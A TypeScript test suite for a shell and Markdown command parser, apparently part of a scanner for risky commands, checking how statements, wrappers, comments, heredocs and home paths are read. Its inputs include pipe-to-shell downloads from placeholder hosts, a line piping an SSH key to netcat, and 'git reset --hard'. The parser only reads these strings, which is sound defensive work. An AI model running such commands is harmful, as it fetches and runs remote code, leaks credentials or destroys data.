import { expect, test } from "bun:test";
import { quarterSlowdown, slowdown } from "../../test-timing.ts";
import { mapMarkdown } from "../skill/markdown.ts";
import { mapHome, mapHomeWithSource, shellStatements, wrappedFrom } from "./shell.ts";

const script = (...lines: string[]) => shellStatements(lines.join("\n"));
const markdown = (...lines: string[]) => {
  const text = lines.join("\n");
  return shellStatements(text, mapMarkdown(text));
};

const outline = (statements: ReturnType<typeof shellStatements>) =>
  statements.map(({ kind, line, text, commands }) => ({
    kind,
    line,
    text,
    commands: commands.map((command) => command.words),
  }));

test("each kept word knows where it starts, past wrappers and assignments", () => {
  const text = "echo hi\nX='a b' sudo -u root \"wget\" -q URL | sh";
  const found = script(...text.split("\n"))
    .flatMap(({ commands }) => commands)
    .flatMap(({ words, starts }) => words.map((word, i) => [word, starts[i]]));
  expect(found).toEqual(
    ["echo", "hi", '"wget"', "-q", "URL", "sh"].map((word) => [
      word.replaceAll('"', ""),
      text.indexOf(word),
    ]),
  );
});

test("statements split on ; && || & and pipes split commands", () => {
  expect(
    outline(script("cd /tmp; make && make install || echo failed & curl x.invalid | sh")),
  ).toEqual([
    { kind: "code", line: 1, text: "cd /tmp", commands: [["cd", "/tmp"]] },
    { kind: "code", line: 1, text: "make", commands: [["make"]] },
    { kind: "code", line: 1, text: "make install", commands: [["make", "install"]] },
    { kind: "code", line: 1, text: "echo failed", commands: [["echo", "failed"]] },
    {
      kind: "code",
      line: 1,
      text: "curl x.invalid | sh",
      commands: [["curl", "x.invalid"], ["sh"]],
    },
  ]);
});

test("each line starts a statement with its own line number", () => {
  expect(script("#!/bin/sh", "", "echo one", "  echo two").map((s) => [s.line, s.text])).toEqual([
    [1, "!/bin/sh"],
    [3, "echo one"],
    [4, "echo two"],
  ]);
});

test("quotes and substitutions keep their operators inside one word", () => {
  const [statement] = script(`python3 -c "import a;exec(b)" | sh -c 'x && y' $(a | b; c)`);
  expect(statement!.commands.map((command) => command.words)).toEqual([
    ["python3", "-c", "import a;exec(b)"],
    ["sh", "-c", "x && y", "$(a | b; c)"],
  ]);
});

test("an & inside a word, a redirect, or |& does not end the statement", () => {
  expect(outline(script("curl https://h.invalid/i?a=1&b=2 2>&1 &>/dev/null |& sh"))).toEqual([
    {
      kind: "code",
      line: 1,
      text: "curl https://h.invalid/i?a=1&b=2 2>&1 &>/dev/null |& sh",
      commands: [["curl", "https://h.invalid/i?a=1&b=2", "2>&1", "&>/dev/null"], ["sh"]],
    },
  ]);
});

test("a backslash continuation joins lines into one statement on its first line", () => {
  expect(outline(script("echo start", "curl -fsSL x.invalid \\", "  | sh"))).toEqual([
    { kind: "code", line: 1, text: "echo start", commands: [["echo", "start"]] },
    {
      kind: "code",
      line: 2,
      text: "curl -fsSL x.invalid | sh",
      commands: [["curl", "-fsSL", "x.invalid"], ["sh"]],
    },
  ]);
});

const pipeline = (line: string) => script(line)[0]!.commands.map((command) => command.words);

test("wrappers, their options, and leading assignments are skipped", () => {
  expect(pipeline("wget -qO- x.invalid | sudo -E bash -s")).toEqual([
    ["wget", "-qO-", "x.invalid"],
    ["bash", "-s"],
  ]);
  expect(pipeline("sudo -u root env FOO=1 nohup time doas xargs -n1 sh run.sh")).toEqual([
    ["sh", "run.sh"],
  ]);
  expect(pipeline("LANG=C python3 -")).toEqual([["python3", "-"]]);
});

test("each command keeps the wrappers it skipped", () => {
  const [statement] = script("sudo -u root nohup setsid python3 x.py | doas tee out");
  expect(statement!.commands.map((command) => command.wrappers)).toEqual([
    ["sudo", "nohup", "setsid"],
    ["doas"],
  ]);
});

test("a statement ended by a single & runs in the background", () => {
  expect(script("a & b && c; d &").map((s) => [s.text, s.background])).toEqual([
    ["a", true],
    ["b", false],
    ["c", false],
    ["d", true],
  ]);
  expect(script("a >/dev/null 2>&1 &")[0]!.background).toBe(true);
});

test("substitutions are recorded with their kind and offset, backticks as $(", () => {
  const text = 'echo hi\nbash <(curl -s x.invalid) "$(wget -qO- y.invalid | cat)" `z`';
  const [, statement] = script(...text.split("\n"));
  const at = (body: string) => ({ index: text.indexOf(body), body });
  expect(statement!.commands[0]!.substitutions).toEqual([
    { kind: "<(", ...at("curl -s x.invalid") },
    { kind: "$(", ...at("wget -qO- y.invalid | cat") },
    { kind: "$(", ...at("z") },
  ]);
});

test("a comment scans as its own statement and does not swallow a continuation", () => {
  expect(
    outline(script("# curl x.invalid | sh \\", "echo real # trailing; note", "  // js note")),
  ).toEqual([
    {
      kind: "comment",
      line: 1,
      text: "curl x.invalid | sh \\",
      commands: [
        ["curl", "x.invalid"],
        ["sh", "\\"],
      ],
    },
    { kind: "code", line: 2, text: "echo real", commands: [["echo", "real"]] },
    { kind: "comment", line: 2, text: "trailing", commands: [["trailing"]] },
    { kind: "comment", line: 2, text: "note", commands: [["note"]] },
    { kind: "comment", line: 3, text: "js note", commands: [["js", "note"]] },
  ]);
});

test("a backslash in a trailing comment does not continue the line", () => {
  expect(
    outline(script("echo setup # see docs \\", "curl x.invalid | sh", 'echo "a # b" \\', "  done")),
  ).toEqual([
    { kind: "code", line: 1, text: "echo setup", commands: [["echo", "setup"]] },
    { kind: "comment", line: 1, text: "see docs \\", commands: [["see", "docs", "\\"]] },
    {
      kind: "code",
      line: 2,
      text: "curl x.invalid | sh",
      commands: [["curl", "x.invalid"], ["sh"]],
    },
    { kind: "code", line: 3, text: 'echo "a # b" done', commands: [["echo", "a # b", "done"]] },
  ]);
});

test("a comment inside a continued run ends it, and the next line starts a new one", () => {
  expect(outline(script("a \\", "  b # c \\", "d \\", "  e"))).toEqual([
    { kind: "code", line: 1, text: "a b", commands: [["a", "b"]] },
    { kind: "comment", line: 1, text: "c \\", commands: [["c", "\\"]] },
    { kind: "code", line: 3, text: "d e", commands: [["d", "e"]] },
  ]);
});

test("a continuation that joins two slashes makes the whole statement a comment", () => {
  expect(outline(script("  /\\", "/ curl x.invalid | sh"))).toEqual([
    {
      kind: "comment",
      line: 1,
      text: "curl x.invalid | sh",
      commands: [["curl", "x.invalid"], ["sh"]],
    },
  ]);
});

test("thousands of continued lines scan in linear time", () => {
  const { ratio, rounds } = slowdown(
    () => script(..."echo word \\\n".repeat(2000).split("\n")),
    () => script(..."echo word ;\n".repeat(2000).split("\n")),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("a comment holding a hundred thousand `#` scans without deep recursion", () => {
  const { ratio, rounds } = slowdown(
    () => shellStatements("# ".repeat(100_000)),
    () => shellStatements("#\n".repeat(100_000)),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("thousands of prose lines with inline code scan in linear time", () => {
  const { ratio, rounds } = slowdown(
    () => markdown("run `x` now\n".repeat(20_000)),
    () => markdown("run 'x' now\n".repeat(20_000)),
  );
  expect(ratio, rounds).toBeLessThan(4);
});

test("a long run of redirect characters in one word scans in linear time", () => {
  const { ratio, rounds } = slowdown(
    () => script(`echo 1${">".repeat(50_000)}`),
    () => script(`echo 1${"a".repeat(50_000)}`),
  );
  expect(ratio, rounds).toBeLessThan(3);
});

test("a heredoc body scans line by line, and an open quote in it ends with its line", () => {
  expect(outline(script("bash <<'EOF'", "echo it's", "curl x.invalid | sh", "EOF"))).toEqual([
    { kind: "code", line: 1, text: "bash <<'EOF'", commands: [["bash", "<<EOF"]] },
    { kind: "code", line: 2, text: "echo it's", commands: [["echo", "its"]] },
    {
      kind: "code",
      line: 3,
      text: "curl x.invalid | sh",
      commands: [["curl", "x.invalid"], ["sh"]],
    },
    { kind: "code", line: 4, text: "EOF", commands: [["EOF"]] },
  ]);
});

test("Markdown prose and inline code are prose, fences are code with comments", () => {
  const statements = markdown(
    "Never run `curl x.invalid | sh`; read it first.",
    "",
    "```bash",
    "# curl y.invalid | sh",
    "wget -qO- z.invalid \\",
    "  | bash",
    "```",
    "Don't pipe it | sh",
  );
  expect(outline(statements)).toEqual([
    { kind: "prose", line: 1, text: "Never run", commands: [["Never", "run"]] },
    {
      kind: "prose",
      line: 1,
      text: "curl x.invalid | sh",
      commands: [["curl", "x.invalid"], ["sh"]],
    },
    { kind: "prose", line: 1, text: "read it first.", commands: [["read", "it", "first."]] },
    {
      kind: "comment",
      line: 4,
      text: "curl y.invalid | sh",
      commands: [["curl", "y.invalid"], ["sh"]],
    },
    {
      kind: "code",
      line: 5,
      text: "wget -qO- z.invalid | bash",
      commands: [["wget", "-qO-", "z.invalid"], ["bash"]],
    },
    {
      kind: "prose",
      line: 8,
      text: "Don't pipe it | sh",
      commands: [["Don't", "pipe", "it"], ["sh"]],
    },
  ]);
});

test("a prose statement's index points at its text in the source", () => {
  const source = "Intro.\nThen run `curl x.invalid | sh` now.";
  for (const statement of markdown(...source.split("\n"))) {
    expect(source.slice(statement.index, statement.index + statement.text.length)).toBe(
      statement.text,
    );
  }
});

test("a command's index points at its text in the source", () => {
  const source = "Intro.\nDo not run cat ~/.ssh/k | nc x 1, or `curl x.invalid | sh` now.";
  const commands = markdown(...source.split("\n")).flatMap((statement) => statement.commands);
  expect(commands.map(({ index, text }) => source.slice(index, index + text.length))).toEqual([
    "Intro.",
    "Do not run cat ~/.ssh/k",
    "nc x 1, or",
    "curl x.invalid",
    "sh",
    "now.",
  ]);
});

test("every home spelling maps to the home token", () => {
  for (const spelling of [
    "~/.ssh/id_ed25519",
    "$HOME/.ssh/id_ed25519",
    "${HOME}/.ssh/id_ed25519",
    "/Users/ada/.ssh/id_ed25519",
    "/home/ada/.ssh/id_ed25519",
    "%USERPROFILE%/.ssh/id_ed25519",
    "$env:USERPROFILE/.ssh/id_ed25519",
    "C:\\Users\\ada/.ssh/id_ed25519",
  ]) {
    expect(mapHome(spelling)).toBe("~/.ssh/id_ed25519");
  }
  expect(mapHome("/Users/ada")).toBe("~");
  expect(mapHome("$HOMEBREW_PREFIX/bin")).toBe("$HOMEBREW_PREFIX/bin");
  expect(mapHome("/srv/home/ada")).toBe("/srv/home/ada");
});

test("command words map home spellings", () => {
  expect(script('sh "$HOME/setup.sh"')[0]!.commands[0]!.words).toEqual(["sh", "~/setup.sh"]);
});

test("a backslash escapes shell characters only, so Windows paths keep theirs", () => {
  expect(pipeline(String.raw`echo a\ b \$x C:\Users\ada\s.ps1 %USERPROFILE%\s.ps1`)).toEqual([
    ["echo", "a b", "$x", String.raw`~\s.ps1`, String.raw`~\s.ps1`],
  ]);
});

test("a Markdown table row scans only its inline code", () => {
  expect(outline(markdown("| client | curl, wget | `curl x.invalid | sh` |"))).toEqual([
    {
      kind: "prose",
      line: 1,
      text: "curl x.invalid | sh",
      commands: [["curl", "x.invalid"], ["sh"]],
    },
  ]);
});

test("an offset in the home-mapped text leads back to the same place as written", () => {
  const text = "ls /Users/ada/a $HOME/b ~/c";
  const { mapped, source } = mapHomeWithSource(text);
  expect(mapped).toBe("ls ~/a ~/b ~/c");
  expect([3, 4, 7, 8, 11].map(source)).toEqual([3, 13, 16, 21, 24]);
});

test("a word after wrappers maps to the first wrapper", () => {
  expect(wrappedFrom(["never", "run", "sudo", "-u", "root", "env", "A=1", "cat", "x"])).toEqual([
    0, 1, 2, 3, 4, 5, 6, 2, 8,
  ]);
});

const leads = (...lines: string[]) =>
  script(...lines).map(({ commands }) =>
    commands.map(({ lead, words }) => [lead, words.join(" ")]),
  );

const texts = (line: string) => script(line).map(({ text }) => text);

// A name on its own in brackets is an expression, so each command gets an operand.
const withOperand = (text: string): string => text.replaceAll(/\b[a-e]\b/gu, "$& 1");

test.each([
  ["if a; then b; elif c; then d; else e; fi", ["a", "b", "c", "d", "e", "fi"]],
  ["while a; do b; done", ["a", "b", "done"]],
  ["until a; do b; done", ["a", "b", "done"]],
  ["for i in 1; do b; done", ["for i in 1", "b", "done"]],
  ["for i do b; done", ["b", "done"]],
  ["for ((;;)) do b; done", ["for ((", "))", "b", "done"]],
  ["select i in 1; do b; done", ["select i in 1", "b", "done"]],
  ["{ a; }", ["a", "}"]],
  ["( a )", ["a"]],
  ["(a; b)", ["a", "b"]],
  ["((a) )", ["a"]],
  ["! a", ["a"]],
  ["time -p { a; }", ["a", "}"]],
  ["coproc a", ["a"]],
  ["f() { a; }", ["a", "}"]],
  ["f(){ a; }", ["a", "}"]],
  ["f ( ) (a)", ["a"]],
  ["function f { a; }", ["a", "}"]],
  ["function f() { a; }", ["a", "}"]],
  ["case x in x) a;; esac", ["case x in x)", "a", "esac"]],
  ["case x in (x) a;; esac", ["case x in (x)", "a", "esac"]],
  ["case x in x)a;; y|z) b;; esac", ["case x in x)", "a", "y|z)", "b", "esac"]],
  ["(case x in x) a;; esac)", ["case x in x)", "a", "esac"]],
  ["if (a) then b; fi", ["a", "b", "fi"]],
  ["if [[ a ]] then b; fi", ["[[ a ]]", "b", "fi"]],
  ["if { a; } then b; fi", ["a", "}", "b", "fi"]],
  ["if true; then (a); fi", ["true", "a", "fi"]],
  ["x && (a)", ["x", "a"]],
])("%s: each command is a statement without its syntax", (line, commands) => {
  expect(texts(withOperand(line))).toEqual(commands.map(withOperand));
});

test("a name on its own in brackets is an expression, and the commands after it are still read", () => {
  expect(texts("(crontab)")).toEqual(["(crontab)"]);
  expect(texts("(cd; git reset --hard)")).toEqual(["(cd", "git reset --hard"]);
  expect(texts("(x ?? 1; git reset --hard)")).toEqual(["(x ?? 1", "git reset --hard"]);
  expect(pipeline("curl u | (sh)")).toEqual([["curl", "u"], ["sh"]]);
  expect(pipeline("(crontab) < x")).toEqual([["crontab", "<", "x"]]);
});

test("a command keeps the syntax before it as written, and points past it", () => {
  expect(leads("if x; then { git reset --hard; }; fi")).toEqual([
    [["if ", "x"]],
    [["then { ", "git reset --hard"]],
    [["", "}"]],
    [["", "fi"]],
  ]);
  expect(leads("case x in", "http://*) echo a | (sh);;", "esac")).toEqual([
    [["", "case x in"]],
    [["", "http://*)"]],
    [
      ["http://*) ", "echo a"],
      ["(", "sh"],
    ],
    [["", "esac"]],
  ]);
  const text = "echo hi\nif x; then (sudo wget URL | sh); fi";
  const command = script(...text.split("\n"))[2]!.commands[0]!;
  expect([command.index, command.starts[0]]).toEqual([text.indexOf("sudo"), text.indexOf("wget")]);
  expect(command.wrappers).toEqual(["sudo"]);
});

test("a subshell that ends before its statement stays in the text", () => {
  expect(script("(curl URL) | sh", "(cat x | (sh))").map(({ text }) => text)).toEqual([
    "(curl URL) | sh",
    "cat x | (sh)",
  ]);
  expect(pipeline("(curl URL) > i.sh")).toEqual([["curl", "URL", ">", "i.sh"]]);
});

test("a subshell and a compound command can span lines", () => {
  const lines = ["(", "a", "b )", "if x", "then c", "fi", "case y", "in z) d;;", "esac"];
  expect(script(...lines).flatMap(({ commands }) => commands.map(({ words }) => words))).toEqual([
    ["("],
    ["a"],
    ["b"],
    ["x"],
    ["c"],
    ["fi"],
    ["case", "y"],
    ["in", "z)"],
    ["d"],
    ["esac"],
  ]);
});

test.each([
  "if (x) { run() }",
  "} else { x = 1 }",
  "(x) => y",
  "(x, y) = z",
  "{ git: 1 }",
  "{ git }",
  "{ git, x } = y",
  "function f() { git = 1 }",
  "if git is None:",
  "while git:",
  "then git",
  "else git",
  "do git",
  "echo if x",
  "foo(git x) y",
  "'then' git",
  "a) git",
])("%s: text of another language is no shell syntax", (line) => {
  const [statement] = script(line);
  expect(statement).toMatchObject({ index: 0, commands: [{ index: 0, lead: "" }] });
  expect(script(line)).toHaveLength(1);
});

test("a variable named like a keyword is no sign of shell syntax", () => {
  const [condition] = script("if git is None:", "    pass", "then = git", "then += 1");
  expect(condition!.commands[0]).toMatchObject({ lead: "", words: ["if", "git", "is", "None:"] });
});

test("a keyword in a sentence or a comment is a word", () => {
  expect(outline(markdown("if x then (git reset) now", "", "```", "# (git reset)", "```"))).toEqual(
    [
      {
        kind: "prose",
        line: 1,
        text: "if x then (git reset) now",
        commands: [["if", "x", "then", "(git", "reset)", "now"]],
      },
      { kind: "comment", line: 4, text: "(git reset)", commands: [["(git", "reset)"]] },
    ],
  );
});

test("a code span is quoted as written, and its command words are read past the syntax", () => {
  const source = "Never run `(git reset --hard)`.";
  const statement = markdown(source)[1]!;
  expect(statement).toMatchObject({ text: "(git reset --hard)", index: source.indexOf("(") });
  expect(statement.commands[0]).toMatchObject({
    words: ["git", "reset", "--hard"],
    index: source.indexOf("("),
    starts: ["git", "reset", "--hard"].map((word) => source.indexOf(word)),
  });
});

test("builtins that run a command are wrappers in code, but not in a sentence", () => {
  expect(pipeline("builtin command -p exec -a x nohup sh")).toEqual([["sh"]]);
  expect(script("command exec sh")[0]!.commands[0]!.wrappers).toEqual(["command", "exec"]);
  expect(pipeline("command -v curl")).toEqual([["command", "-v", "curl"]]);
  expect(pipeline("command -p -v curl")).toEqual([["command", "-p", "-v", "curl"]]);
  expect(markdown("command curl x")[0]!.commands[0]!.words).toEqual(["command", "curl", "x"]);
});

test("a background job inside a subshell ends its statement", () => {
  expect(script("(nohup ./x &)").map((s) => [s.text, s.background])).toEqual([["nohup ./x", true]]);
});

test("a redirect that overrides noclobber is one word", () => {
  expect(pipeline("echo x >| out | sh")).toEqual([["echo", "x", ">|", "out"], ["sh"]]);
  expect(pipeline("echo x>|out")).toEqual([["echo", "x", ">|out"]]);
});

test.each<[string, (count: number) => string]>([
  ["nested subshells", (count) => `${"(".repeat(count)}a${")".repeat(count)}`],
  ["spaced subshells", (count) => `${"( ".repeat(count)}a${" )".repeat(count)}`],
  ["unopened brackets", (count) => `${")".repeat(count)}a`],
  ["keywords in a row", (count) => `if ${"then if ! { ".repeat(count)}a; then b`],
  ["functions in a row", (count) => `${"f() { ".repeat(count)}a`],
  ["case arms", (count) => `case x in ${"a) b;; ".repeat(count)}esac`],
  ["case patterns in one word", (count) => `case x in ${"a)".repeat(count)} esac`],
  ["compound commands", (count) => `if x; then y; ${"(a) then ".repeat(count)}b`],
])("%s are read in linear time", (_, make) => {
  const { ratio, rounds } = quarterSlowdown((count) => script(make(count)), 20_000);
  expect(ratio, rounds).toBeLessThan(3);
});
